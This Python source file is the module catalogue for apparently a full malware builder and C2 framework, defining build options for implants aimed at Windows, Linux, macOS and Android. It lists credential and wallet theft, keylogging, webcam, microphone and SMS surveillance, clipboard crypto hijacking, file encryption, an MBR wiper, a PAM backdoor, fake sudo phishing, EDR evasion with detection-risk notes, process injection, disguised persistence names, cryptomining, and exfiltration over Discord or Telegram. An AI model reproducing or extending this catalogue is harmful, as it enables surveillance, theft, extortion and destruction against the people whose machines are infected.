"""The one module catalogue.

The build page reads this through GET /api/modules, and the compiler reads the
option defaults from here, so an option cannot exist in one place and not the
other. Before this file there were two copies and they disagreed: the page
offered six recon checks, the compiler baked four in.
"""

MODULE_CATALOG = {
    "targets": {
        "os": [
            {"name": "windows", "description": "Windows (mingw cross-compile)"},
            {"name": "linux",   "description": "Linux (native gcc)"},
            {"name": "android", "description": "Android (APK)"},
            {"name": "macos",   "description": "macOS (osxcross: .app, .dmg or Mach-O)"}
        ],
        "arch": [
            {"name": "x64",       "description": "x86-64",                    "platforms": ["windows", "linux", "macos"]},
            {"name": "x86",       "description": "x86 32-bit",                "platforms": ["windows", "linux"]},
            {"name": "aarch64",   "description": "ARM64 (Graviton / RPi 4+)", "platforms": ["linux"]},
            {"name": "armhf",     "description": "ARMv7 hard-float (RPi 2/3)","platforms": ["linux"]},
            {"name": "arm64",     "description": "Apple silicon (M1+)",       "platforms": ["macos"]},
            {"name": "universal", "description": "Universal (x64 + arm64)",   "platforms": ["macos"]},
        ],
        "libc": [
            {"name": "glibc", "description": "glibc (default, requires matching glibc on target)"},
            {"name": "musl",  "description": "musl (fully static, no glibc dependency)"},
        ]
    },
    "capabilities": [
        {
            "name": "shell",
            "category": "EXECUTION",
            "description": "Reverse shell",
            "platforms": ["windows", "linux", "android", "macos"],
            "options": {
                "shell_binary": {"type": "text", "default": "", "platform": "desktop"},
                "manual_only":  {"type": "checkbox", "default": True}
            }
        },
        {
            "name": "recon",
            "category": "COLLECTION",
            "description": "Device & network reconnaissance",
            "platforms": ["windows", "linux", "android", "macos"],
            "options": {
                "checks": {"type": "multiselect", "choices": ["system_info", "network", "processes", "security_products", "installed_software", "domain_recon"], "default": ["system_info", "network", "processes", "security_products", "installed_software", "domain_recon"], "platform": "desktop"},
                "manual_only": {"type": "checkbox", "default": True}
            }
        },
        {
            "name": "file_exfil",
            "category": "COLLECTION",
            "description": "Search & exfiltrate documents",
            "platforms": ["windows", "linux", "android", "macos"],
            "options": {
                "max_depth":     {"type": "number", "default": 5, "platform": "desktop"},
                "max_file_size": {"type": "number", "default": 52428800, "platform": "desktop"},
                "manual_only":   {"type": "checkbox", "default": True}
            }
        },
        {
            "name": "nfc_relay",
            "category": "COLLECTION",
            "description": "Contactless card emulation relay (HCE + stored APDU answers)",
            "platforms": ["android"],
            "options": {
                "manual_only": {"type": "checkbox", "default": True}
            }
        },
        {
            "name": "credentials",
            "category": "COLLECTION",
            "description": "Browser passwords, cookies, cards, wallet extensions, desktop wallets, SSH keys, WiFi",
            "platforms": ["windows", "linux", "macos"],
            "options": {
                "browsers":    {"type": "checkbox", "default": True,  "description": "Chromium & Firefox browser data"},
                "wallets":     {"type": "checkbox", "default": True,  "description": "Extension wallets & desktop wallets"},
                "ssh_keys":    {"type": "checkbox", "default": True,  "description": "SSH private keys"},
                "wifi":        {"type": "checkbox", "default": True,  "description": "WiFi passwords (Windows only)", "platform": "windows"},
                "password_managers": {"type": "checkbox", "default": True, "description": "KeePass, 1Password, Bitwarden, LastPass vault extraction"},
                "manual_only": {"type": "checkbox", "default": True}
            }
        },
        {
            "name": "download_exec",
            "category": "EXECUTION",
            "description": "Download & execute payloads in-memory",
            "platforms": ["windows", "linux"],
            "options": {}
        },
        {
            "name": "audio",
            "category": "COLLECTION",
            "description": "Microphone recording",
            "platforms": ["windows", "linux", "android"],
            "options": {
                "manual_only":  {"type": "checkbox", "default": True},
                "duration":    {"type": "number", "default": 10},
                "sample_rate": {"type": "number", "default": 8000, "platform": "desktop"},
                "auto_record_apps": {"type": "list", "default": [], "description": "Auto-record when these apps are running (e.g. Zoom.exe, Teams.exe)", "platform": "desktop"}
            }
        },
        {
            "name": "selfdestruct",
            "category": "UTILITY",
            "description": "Self-destruct & trace cleanup",
            "platforms": ["windows", "linux", "android", "macos"],
            "options": {
                "trigger":          {"type": "select", "choices": ["c2_command", "timer"], "default": "c2_command", "platform": "desktop"},
                "timer_ticks":      {"type": "number", "default": 1000, "platform": "desktop"},
                "clean_persistence":{"type": "checkbox", "default": True, "platform": "desktop"},
                "clear_logs":       {"type": "checkbox", "default": False, "platform": "desktop"},
                "secure_delete":    {"type": "checkbox", "default": True, "platform": "desktop"}
            }
        },
        {
            "name": "evasion",
            "category": "EXECUTION",
            "description": "Anti-analysis & sandbox evasion",
            "platforms": ["windows", "linux", "macos"],
            "options": {
                "techniques": {"type": "multiselect", "choices": ["sandbox_detect", "sleep_obf", "sleep_mask_v2", "unhook", "amsi_patch", "etw_patch", "indirect_syscalls", "hwbp_syscalls", "stack_spoof", "module_stomp", "syscall_diversify", "memory_cloak", "dll_notify_remove", "minifilter_remove"], "default": ["sandbox_detect", "sleep_obf", "amsi_patch", "etw_patch", "indirect_syscalls"],
                                "platform_hints": {"unhook": "windows", "amsi_patch": "windows", "etw_patch": "windows", "indirect_syscalls": "windows", "hwbp_syscalls": "windows", "sleep_mask_v2": "windows", "stack_spoof": "windows", "module_stomp": "windows", "syscall_diversify": "windows", "memory_cloak": "windows", "dll_notify_remove": "windows", "minifilter_remove": "windows"},
                                "detection_risk": {
                                    "hwbp_syscalls": {"level": "med", "msg": "Hardware breakpoints live in the thread context, so no ntdll byte changes. But Dr7 on a non-debugged thread is unusual and some EDRs read debug registers of suspended threads; the VEH handler is visible in the handler list"},
                                    "sleep_mask_v2": {"level": "med", "msg": "The mask still changes image protection twice per sleep, and the PE header is encrypted with the image. Memory scanners that read during sleep see high entropy where a module should be"},
                                    "minifilter_remove": {"level": "high", "msg": "FilterDetach on kernel minifilters (WdFilter, csagent) generates kernel ETW telemetry; caught by Defender/CS/Sentinel and silently fails without SE_LOAD_DRIVER"},
                                    "dll_notify_remove": {"level": "high", "msg": "Manipulating LdrpDllNotificationList is specifically monitored by CrowdStrike and SentinelOne; triggers behavioral alert"},
                                    "amsi_patch": {"level": "high", "msg": "Direct AmsiScanBuffer patch (0xB8 0x57...) is a well-known sig; Defender Tamper Protection blocks it. HWBP path is used on x64 but still flagged by CS/Sentinel"},
                                    "etw_patch": {"level": "high", "msg": "Writing xor eax,eax/ret to EtwEventWrite is one of the most-detected IOCs; Defender + CS watch for it explicitly"},
                                    "unhook": {"level": "med", "msg": "Now uses \\KnownDlls\\ntdll.dll section (no file I/O) as primary path. Disk read fallback still triggers ETW TargetFilename event caught by CS/Sentinel"},
                                    "module_stomp": {"level": "med", "msg": "LoadLibrary of a sacrificial DLL generates a DLL-load event; msftedit/xpsservices are low-noise choices but still detectable by memory scanners looking for non-zero .text sections"},
                                    "memory_cloak": {"level": "med", "msg": "PAGE_NOACCESS on PE image region is unusual; heuristic memory scanners flag it. Access violation handler is visible in VEH chain"}
                                }},
                "min_cpus":       {"type": "number", "default": 2},
                "min_ram_gb":     {"type": "number", "default": 4},
                "min_uptime_ms":  {"type": "number", "default": 600000, "platform": "windows"},
                "min_uptime_secs":{"type": "number", "default": 600, "platform": "linux"},
                "sandbox_action": {"type": "select", "choices": ["exit", "sleep_long", "crash"], "default": "exit"},
                "obf_step_ms":    {"type": "number", "default": 100, "platform": "windows", "label": "Sleep obf step (ms)"},
                "adaptive":         {"type": "checkbox", "default": True, "platform": "desktop"}
            }
        },
        {
            "name": "clipboard",
            "category": "COLLECTION",
            "description": "Clipboard monitoring & crypto hijack",
            "platforms": ["windows", "linux", "macos"],
            "options": {
                "manual_only":   {"type": "checkbox", "default": True},
                "poll_interval": {"type": "number", "default": 5, "platform": "desktop"},
                "crypto_hijack": {"type": "checkbox", "default": False, "platform": "desktop"},
                "btc_address":   {"type": "text", "default": "", "platform": "desktop"},
                "eth_address":   {"type": "text", "default": "", "platform": "desktop"}
            }
        },
        {
            "name": "keylogger",
            "category": "COLLECTION",
            "description": "Keystroke capture (Android: input field capture via Accessibility Service)",
            "platforms": ["windows", "linux", "android", "macos"],
            "options": {
                "manual_only":     {"type": "checkbox", "default": True},
                "exfil_method":    {"type": "select", "choices": ["c2", "file"], "default": "c2", "platform": "desktop"},
                "flush_interval":  {"type": "number", "default": 5, "platform": "desktop"},
                "flush_threshold": {"type": "number", "default": 256, "platform": "desktop"},
                "filter_processes": {"type": "list", "default": [], "description": "Only log keystrokes when foreground is one of these processes (empty = log all)", "platform": "windows"},
                "linux_backend":    {"type": "select", "choices": ["auto", "xrecord", "evdev"], "default": "auto", "platform": "linux", "label": "Linux backend (auto: X11 XRecord first, then evdev)"},
            }
        },
        {
            "name": "screenshot",
            "category": "COLLECTION",
            "description": "Screen capture",
            "platforms": ["windows", "linux", "macos"],
            "options": {
                "capture_interval": {"type": "number", "default": 30, "platform": "desktop"},
                "max_width":        {"type": "number", "default": 1920},
                "manual_only":      {"type": "checkbox", "default": True}
            }
        },
        {
            "name": "camera",
            "category": "COLLECTION",
            "description": "Camera capture (Android)",
            "platforms": ["android"],
            "options": {
                "manual_only": {"type": "checkbox", "default": True}
            }
        },
        {
            "name": "sms",
            "category": "COLLECTION",
            "description": "SMS dump & intercept (Android)",
            "platforms": ["android"],
            "options": {
                "manual_only": {"type": "checkbox", "default": True}
            }
        },
        {
            "name": "location",
            "category": "COLLECTION",
            "description": "GPS location (Android)",
            "platforms": ["android"],
            "options": {
                "manual_only": {"type": "checkbox", "default": True}
            }
        },
        {
            "name": "webcam",
            "category": "COLLECTION",
            "description": "Webcam capture",
            "platforms": ["windows", "linux"],
            "options": {
                "capture_interval": {"type": "number", "default": 60},
                "manual_only":      {"type": "checkbox", "default": True},
                "width":            {"type": "number", "default": 640},
                "height":           {"type": "number", "default": 480}
            }
        },
        {
            "name": "persistence",
            "category": "PERSISTENCE",
            "description": "Persistence (Windows registry/task/service, Linux cron/systemd/bashrc/XDG, macOS LaunchAgent/cron/RC)",
            "platforms": ["windows", "linux", "macos"],
            "options": {
                "methods":           {"type": "multiselect", "platform": "windows",
                                      "choices": ["windows_load", "screensaver", "logon_script", "default_file_assoc", "silent_exit", "winlogon_notify", "scheduled_task", "startup_folder", "wmi_event", "service", "com_hijack", "print_monitor", "ifeo", "appinit_dlls", "netsh_helper", "bits_persist"],
                                      "default": ["windows_load", "logon_script"],
                                      "admin_required": {"silent_exit": True, "winlogon_notify": True, "wmi_event": True, "service": True, "scheduled_task": "partial", "print_monitor": True, "ifeo": True, "appinit_dlls": True, "netsh_helper": True, "bits_persist": True}},
                "linux_methods":     {"type": "multiselect", "platform": "linux",
                                      "choices": ["crontab", "systemd_user", "systemd_timer",
                                                  "systemd_socket", "systemd_transient",
                                                  "bashrc", "xdg_autostart",
                                                  "shell_rcs", "systemd_system", "init_d", "rc_local",
                                                  "profile_d", "udev_rule", "at_job", "authorized_keys",
                                                  "ld_preload"],
                                      "default": ["crontab", "bashrc", "xdg_autostart"],
                                      "admin_required": {
                                          "systemd_system": True, "init_d": True, "rc_local": True,
                                          "profile_d": True, "udev_rule": True
                                      }},
                "exe_name":          {"type": "text",   "default": "mscorsvw", "platform": "windows"},
                "task_name":         {"type": "text",   "default": "ProgramDataUpdater", "platform": "windows"},
                "startup_filename":  {"type": "text",   "default": "OneDriveSync", "platform": "windows"},
                "wmi_filter":        {"type": "text",   "default": "CoreFilter", "platform": "windows"},
                "wmi_consumer":      {"type": "text",   "default": "CoreConsumer", "platform": "windows"},
                "service_name":      {"type": "text",   "default": "WindowsCoreService", "platform": "windows"},
                "service_display":   {"type": "text",   "default": "Windows Core Service", "platform": "windows"},
                "task_interval":     {"type": "number", "default": 15, "platform": "windows"},
                "screensaver_timeout": {"type": "number", "default": 60, "platform": "windows"},
                "silent_exit_target":  {"type": "text", "default": "backgroundTaskHost.exe", "platform": "windows"},
                "assoc_ext":           {"type": "text", "default": "txt", "platform": "windows"},
                "ifeo_target":         {"type": "text", "default": "sethc.exe", "platform": "windows"},
                "monitor_name":        {"type": "text", "default": "NT Print Monitor", "platform": "windows"},
                "monitor_dll":         {"type": "text", "default": "mscormon", "platform": "windows"},
                "netsh_name":          {"type": "text", "default": "nshwfp2", "platform": "windows"},
                "netsh_dll":           {"type": "text", "default": "nshwfp2", "platform": "windows"},
                "bits_name":           {"type": "text", "default": "WindowsUpdate", "platform": "windows"},
                "recheck_interval":    {"type": "number", "default": 60},
                "cron_interval":       {"type": "number", "default": 5, "platform": "linux"},
                "desktop_name":        {"type": "text", "default": "dbus-notifier", "platform": "linux"},
                "linux_service_name":  {"type": "text", "default": "systemd-resolved-helper", "platform": "linux",
                                       "label": "Service/unit name"},
                "linux_service_desc":  {"type": "text", "default": "Network Name Resolution Helper", "platform": "linux",
                                       "label": "Service description (shown in systemctl)"},
                "linux_timer_interval": {"type": "number", "default": 5, "platform": "linux",
                                        "label": "Timer interval (minutes, systemd_timer method)"},
                "linux_socket_port":   {"type": "number", "default": 49217, "platform": "linux",
                                       "label": "Socket listen port (systemd_socket method)"},
                "ssh_pubkey":          {"type": "text", "default": "", "platform": "linux",
                                       "label": "SSH public key (authorized_keys)"}
            }
        },
        {
            "name": "toast",
            "category": "EXECUTION",
            "description": "Spoof Windows toast notifications",
            "platforms": ["windows"],
            "manual_only": True,
            "options": {}
        },
        {
            "name": "process_inject",
            "category": "EXECUTION",
            "description": "Inject shellcode/self into remote process. Multi-technique: choose which injection methods to compile in; select technique at runtime.",
            "platforms": ["windows", "linux", "macos"],
            "manual_only": True,
            "options": {
                "techniques": {
                    "type": "multiselect",
                    "label": "Injection techniques (compiled in)",
                    "choices": ["classic", "ntcreatethread", "apc_queue", "special_apc", "section_map", "poolparty", "module_stomp", "thread_hijack", "callback", "early_bird", "callback_timer", "callback_threadpool", "callback_hook", "hollow", "proc_mem"],
                    "default": ["classic"],
                    "description": "All selected techniques are compiled in. Operator picks technique at runtime.",
                    "platform_hints": {
                        "classic": "windows", "ntcreatethread": "windows", "apc_queue": "windows",
                        "special_apc": "windows", "section_map": "windows",
                        "poolparty": "windows", "module_stomp": "windows",
                        "thread_hijack": "windows", "callback": "windows", "early_bird": "windows",
                        "callback_timer": "windows", "callback_threadpool": "windows",
                        "callback_hook": "windows", "hollow": "windows", "proc_mem": "linux"
                    },
                    "detection_risk": {
                        "special_apc": {"level": "med", "msg": "NtQueueApcThreadEx2 with the SPECIAL_USER_APC flag is newer than the hooks most EDRs carry, but an APC to every thread of a foreign process is a strong behavioural signal"},
                        "section_map": {"level": "low", "msg": "No VirtualAllocEx and no WriteProcessMemory in the target. A PAGE_EXECUTE_READWRITE section view in a foreign process is still visible to memory scanners"},
                        "poolparty": {"level": "med", "msg": "No CreateRemoteThread and no APC. A worker factory created in a foreign process is a rare event and some EDRs alert on NtCreateWorkerFactory alone"},
                        "module_stomp": {"level": "med", "msg": "The payload sits in a legitimately loaded image section, but the .text of a system DLL becomes PAGE_EXECUTE_READWRITE and its bytes no longer match the file on disk"}
                    }
                },
                "inject_on_startup": {
                    "type": "checkbox",
                    "label": "Inject on startup (migrate)",
                    "default": False,
                    "description": "Migrate implant into another process immediately on startup",
                    "platform": "windows"
                },
                "startup_technique": {
                    "type": "select",
                    "label": "Startup technique",
                    "choices": ["hollow", "classic", "ntcreatethread", "apc_queue", "thread_hijack", "early_bird"],
                    "default": "hollow",
                    "description": "Injection method used for startup migration",
                    "platform": "windows"
                },
                "target_process": {
                    "type": "text",
                    "label": "Default target process",
                    "default": "explorer.exe",
                    "placeholder": "Process name to inject into"
                },
                "spawn_process": {
                    "type": "text",
                    "label": "Sacrificial process (hollow/early_bird)",
                    "default": "notepad.exe",
                    "placeholder": "Process to spawn and hollow into",
                    "platform": "windows"
                },
                "dylib_path": {
                    "type": "text",
                    "label": "Dylib path (macOS)",
                    "default": "",
                    "placeholder": "/tmp/payload.dylib",
                    "description": "Path to .dylib on the target to inject via task_for_pid + dlopen thread",
                    "platform": "macos"
                }
            }
        },
        {
            "name": "remote_desktop",
            "category": "REMOTE_ACCESS",
            "description": "Real-time remote desktop streaming (JPEG + TCP) with mouse/keyboard injection, or enable OS RDP/VNC",
            "platforms": ["windows", "linux"],
            "manual_only": True,
            "options": {
                "scale":          {"type": "number", "default": 50, "description": "Capture scale % (lower = smaller frames, faster)"},
                "quality":        {"type": "number", "default": 40, "description": "JPEG quality (1-100, lower = smaller frames)"},
                "nla":            {"type": "checkbox", "default": True, "description": "NLA for RDP enable mode", "platform": "windows"},
                "create_user":    {"type": "checkbox", "default": False, "description": "Create hidden admin (RDP enable mode)", "platform": "windows"},
                "linux_method":   {"type": "select", "choices": ["xrdp", "x11vnc"], "default": "xrdp", "platform": "linux"},
                "vnc_password":   {"type": "text", "default": "", "placeholder": "VNC password for x11vnc", "platform": "linux"},
                "vnc_port":       {"type": "number", "default": 5900, "platform": "linux"}
            }
        },
        {
            "name": "wiper",
            "category": "DESTRUCTIVE",
            "description": "Full filesystem wipe with MBR overwrite (Windows) and forced shutdown",
            "platforms": ["windows", "linux"],
            "manual_only": True,
            "options": {}
        },
        {
            "name": "encrypt",
            "category": "DESTRUCTIVE",
            "description": "AES-256-CBC file encryption (key fetched from server, not in binary)",
            "platforms": ["windows", "linux", "macos"],
            "manual_only": True,
            "options": {}
        },
        {
            "name": "watchdog",
            "category": "PERSISTENCE",
            "description": "Watchdog process — respawns implant if killed",
            "platforms": ["windows", "macos"],
            "options": {
                "masq_name": {
                    "type": "text",
                    "default": "",
                    "placeholder": "e.g. svchost.exe",
                    "description": "Process name to masquerade as"
                },
                "interval": {
                    "type": "number",
                    "default": 10,
                    "description": "How often to check if parent is alive (seconds)"
                },
                "delay_min": {
                    "type": "number",
                    "default": 30,
                    "description": "Minimum delay before relaunching (seconds)"
                },
                "delay_max": {
                    "type": "number",
                    "default": 120,
                    "description": "Maximum delay before relaunching (seconds)"
                },
                "orphan_ttl": {
                    "type": "number",
                    "default": 86400,
                    "description": "Self-destruct after parent dead this long (seconds)"
                }
            }
        },
        {
            "name": "pam",
            "category": "PERSISTENCE",
            "description": "PAM backdoor — capture SSH/sudo/login passwords in plaintext + magic password bypass (requires root, gcc on target)",
            "platforms": ["linux"],
            "manual_only": True,
            "options": {
                "magic_password": {
                    "type": "text",
                    "default": "",
                    "placeholder": "leave empty for capture-only",
                    "description": "Backdoor password (always grants auth)"
                },
                "log_file": {
                    "type": "text",
                    "default": "/var/tmp/.cache_svc",
                    "description": "Path to store captured credentials"
                },
                "pam_target": {
                    "type": "select",
                    "choices": ["sshd", "common-auth", "sudo", "all"],
                    "default": "sshd",
                    "description": "PAM config to hook"
                },
                "so_name": {
                    "type": "text",
                    "default": ".security_cache",
                    "description": ".so filename (without extension)"
                }
            }
        },
        {
            "name": "ssh_harvest",
            "category": "COLLECTION",
            "description": "SSH key harvesting — sweeps all user home dirs for private keys, known_hosts, SSH configs, and shell history SSH commands",
            "platforms": ["linux"],
            "manual_only": True,
            "options": {}
        },
        {
            "name": "antiforensics",
            "category": "EVASION",
            "description": "Anti-forensics: clean utmp/wtmp/btmp/lastlog/auth.log login traces, timestomping",
            "platforms": ["linux"],
            "manual_only": True,
            "options": {
                "auto_clean_on_exit": {"type": "checkbox", "default": False, "label": "Auto-clean on exit"},
            }
        },
        {
            "name": "fakesudo",
            "category": "COLLECTION",
            "description": "Credential phishing: fake sudo wrapper, SSH_ASKPASS hook, on-demand fake polkit dialog",
            "platforms": ["linux"],
            "manual_only": True,
            "options": {}
        },
        {
            "name": "miner",
            "category": "UTILITY",
            "description": "Crypto miner: XMR via RandomX (CPU) or ETC/RVN via Etchash/KawPoW (GPU/OpenCL). macOS: CPU (RandomX) only — OpenCL/Metal GPU not supported.",
            "platforms": ["windows", "linux", "macos"],
            "manual_only": True,
            "options": {
                "cpu_enabled":   {"type": "checkbox", "default": True,  "label": "Enable CPU mining (XMR/RandomX)"},
                "cpu_pool":      {"type": "text", "default": "pool.supportxmr.com:3333", "label": "XMR Pool (host:port)", "visible_if": {"cpu_enabled": [True]}},
                "cpu_wallet":    {"type": "text", "default": "", "label": "XMR Wallet address", "visible_if": {"cpu_enabled": [True]}},
                "cpu_worker":    {"type": "text", "default": "w1", "label": "XMR Worker name", "visible_if": {"cpu_enabled": [True]}},
                "cpu_pass":      {"type": "text", "default": "x", "label": "XMR Pool password", "visible_if": {"cpu_enabled": [True]}},
                "threads":       {"type": "number", "default": 2, "label": "CPU threads", "visible_if": {"cpu_enabled": [True]}},
                "auto_threads":  {"type": "checkbox", "default": False, "label": "Use all cores (auto-detect)", "visible_if": {"cpu_enabled": [True]}},
                "throttle":      {"type": "number", "default": 80, "label": "Throttle % (0-100)", "visible_if": {"cpu_enabled": [True]}},
                "gpu_enabled":   {"type": "checkbox", "default": False, "label": "Enable GPU mining (ETC/RVN via OpenCL)"},
                "gpu_algo":      {"type": "select", "choices": ["kawpow", "etchash"], "choice_labels": {"kawpow": "RVN — KawPoW", "etchash": "ETC — Etchash"}, "default": "kawpow", "label": "GPU Coin / Algorithm", "visible_if": {"gpu_enabled": [True]}},
                "gpu_pool":      {"type": "text", "default": "rvn.2miners.com:6060", "label": "GPU Pool (host:port)", "visible_if": {"gpu_enabled": [True]}, "placeholder_from": "gpu_algo", "placeholders": {"kawpow": "rvn.2miners.com:6060", "etchash": "etc2.ethermine.org:4444"}},
                "gpu_wallet":    {"type": "text", "default": "", "label": "GPU Wallet address", "visible_if": {"gpu_enabled": [True]}},
                "gpu_worker":    {"type": "text", "default": "w1", "label": "GPU Worker name", "visible_if": {"gpu_enabled": [True]}},
                "gpu_pass":      {"type": "text", "default": "x", "label": "GPU Pool password", "visible_if": {"gpu_enabled": [True]}},
                "gpu_auto_intensity": {"type": "checkbox", "default": True, "label": "Auto GPU work size", "description": "Query the device at runtime for compute units and max work group size, then pick the optimal launch size automatically.", "visible_if": {"gpu_enabled": [True]}},
                "gpu_intensity": {"type": "number", "default": 8192, "label": "GPU work size (nonces/launch)", "description": "Nonces dispatched per OpenCL kernel launch. Higher = better GPU utilisation, more VRAM pressure.", "visible_if": {"gpu_enabled": [True], "gpu_auto_intensity": [False]}},
                "auto_start":    {"type": "checkbox", "default": False, "label": "Auto-start on launch", "description": "Start mining automatically without a C2 command (8s after first checkin)"},
                "task_mgr_pause": {"type": "checkbox", "default": False, "label": "Pause when Task Manager open", "description": "Automatically pause mining when process monitors (Task Manager, htop, btop, etc.) are detected"},
            }
        },
        {
            "name": "msf_tunnel",
            "category": "EXECUTION",
            "description": "Metasploit TCP tunnel — routes MSF sessions through the C2 channel for pivoting and staged payload delivery",
            "platforms": ["windows", "linux"],
            "manual_only": True,
            "options": {}
        },
        {
            "name": "discord",
            "category": "EXFIL",
            "description": "Direct Discord C2 — implant uses a Discord bot token to create channels in your server and send all data there, bypassing the C2 server",
            "platforms": ["windows"],
            "admin_only": True,
            "manual_only": True,
            "options": {
                "bot_token":       {"type": "text",   "default": "", "label": "Bot token",        "placeholder": "Bot token from Discord Developer Portal"},
                "guild_id":        {"type": "text",   "default": "", "label": "Server ID (Guild ID)", "placeholder": "Right-click server → Copy Server ID"},
                "operator_role_id":{"type": "text",   "default": "", "label": "Operator Role ID (optional)", "placeholder": "Role ID to auto-assign to bot"}
            }
        },
        {
            "name": "telegram",
            "category": "EXFIL",
            "description": "Direct Telegram C2 — implant uses a Telegram bot token to send all data directly to your chat, bypassing the C2 server",
            "platforms": ["windows"],
            "admin_only": True,
            "manual_only": True,
            "options": {
                "bot_token": {"type": "text", "default": "", "label": "Bot token",  "placeholder": "Token from @BotFather"},
                "chat_id":   {"type": "text", "default": "", "label": "Chat ID",    "placeholder": "Your chat/group ID"}
            }
        },
    ],
    "obfuscation": [
        {"name": "ollvm", "description": "LLVM obfuscation (ollvm-mingw) — enables CFG flattening, bogus control flow, MBA substitution, string obfuscation", "platforms": ["windows"]},
        {"name": "cfg_flatten", "description": "Control Flow Flattening (-mllvm -fla)", "parent": "ollvm"},
        {"name": "bogus_cf", "description": "Bogus Control Flow (-mllvm -bcf)", "parent": "ollvm"},
        {"name": "substitution", "description": "MBA / Instruction Substitution (-mllvm -sub)", "parent": "ollvm"},
        {"name": "string_obf", "description": "String Obfuscation (-mllvm -sobf)", "parent": "ollvm"},
        {"name": "vm_protect", "description": "VM code virtualization (covirt) — converts critical code to custom bytecode interpreter", "platforms": ["windows"]},
        {"name": "api_hashing", "description": "Resolve WinAPI by hash (PEB walking, no static imports)", "platforms": ["windows"]},
        {"name": "pe_crypter", "description": "ChaCha20-encrypted + reflective in-memory loader (no BCrypt, no PEB walking). Staged mode: small dropper fetches the stage with the GS2 protocol — length-prefixed, ChaCha20-Poly1305 authenticated, resumable, multi-endpoint, mapped through NtCreateSection."}
    ],
    "entry_points":    ["main", "dllmain", "service"],
    "output_formats":  ["exe", "dll", "so"],
}


def capability(name: str) -> dict | None:
    """Return one capability entry by name, or None."""
    for cap in MODULE_CATALOG["capabilities"]:
        if cap.get("name") == name:
            return cap
    return None


def option_default(cap_name: str, option: str):
    """The default the build page shows for one option of one capability."""
    cap = capability(cap_name) or {}
    return ((cap.get("options") or {}).get(option) or {}).get("default")
